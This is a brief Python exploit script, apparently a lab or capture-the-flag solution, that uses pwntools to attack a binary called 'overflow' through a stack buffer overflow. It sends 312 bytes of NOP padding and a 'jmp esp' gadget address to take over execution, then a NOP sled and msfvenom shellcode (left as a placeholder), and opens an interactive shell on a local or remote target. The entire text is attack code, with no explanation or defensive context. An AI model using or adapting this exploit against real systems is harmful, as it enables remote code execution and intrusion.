
from pwn import *

def start(argv=[], *a, **kw):
    if args.REMOTE:  # remote -> python3 exp.py 'ADDRESS' 'PORT'
        return remote(sys.argv[1], sys.argv[2], *a, **kw)
    else:  # local
        return process([binary] + argv, *a, **kw)

binary = "(PATH OF ./overflow BINARY)"

elf = context.binary = ELF(binary, checksec=False)

p = start()
buffer = 312

jmp_esp = asm('jmp esp')
jmp_esp = next(elf.search(jmp_esp))

buf = (MSFVENOM SHELLCODE HERE)

# payload
payload = flat(
    asm('nop') * buffer, # padding to 312 offset (before EIP)
    jmp_esp, # address to jmp_esp call
    asm('nop') * 100, # nop sled
    buf # shellcode
)

write("payload", payload)

p.sendlineafter(b':', payload)
p.interactive()
